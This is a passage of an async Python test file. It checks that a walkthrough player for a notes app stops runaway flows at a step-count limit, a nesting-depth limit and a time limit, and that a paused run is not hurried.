        assert (result.outcome, result.cause) == ("not_judged", "cannot") and why in result.why, result.why
        assert asyncio.get_running_loop().time() - began < 2


async def test_steps_without_end_end() -> None:
    twice = "".join(f"  p{n}: [{{ use: p{n + 1} }}, {{ use: p{n + 1} }}]\n" for n in range(15))
    app = notes()
    many = await played(app, "  - use: p0\n", top=f"parts:\n{twice}  p15: [{{ see: New note }}]")
    assert (many.outcome, many.cause) == ("not_judged", "stopped") and "more than 5,000 steps" in many.why
    assert len(many.steps) <= STEPS_MAX + PARTS_DEEP and app.closed == 1
    deep = "".join(f"  p{n}: [{{ use: p{n + 1} }}]\n" for n in range(2000))
    down = await played(notes(), "  - use: p0\n", top=f"parts:\n{deep}  p2000: [{{ see: New note }}]")
    assert (down.outcome, down.cause) == ("not_judged", "cannot") and "more than 20 deep" in down.why
    # Passed over, a step is a step too: nothing is looked at between them.
    over = await played(
        notes(), "  - use: p0\n", top=f"parts:\n{twice}  p15: [{{ see: x, only: web }}]", places=["phone"]
    )
    assert over.cause == "stopped"


async def test_a_try_takes_no_longer_than_it_may_and_is_not_hurried_while_it_is_held() -> None:
    app = notes()
    steps = "".join(f"  - see: {{ button: Never {n} }}\n    within: 5m\n    if: true\n" for n in range(9))
    result = await played(app, steps, limit_s=600)
    assert (result.outcome, result.cause) == ("not_judged", "stopped") and "after 10 minutes" in result.why
    assert app.clock() <= 601 and app.closed == 1

    held = notes()
    playing = player(held, limit_s=60)

    def told(event: FlowEvent) -> None:
        if event.kind == "ended_step" and event.step is not None and event.step.number == "1":
            playing.pause()
        if event.kind == "paused":
            held.now += 1000
            playing.go_on()

    two = read_walkthrough("name: n\nsteps:\n  - see: New note\n  - see: New note\n")
    assert (await playing.run(two, told=told)).outcome == "passed"
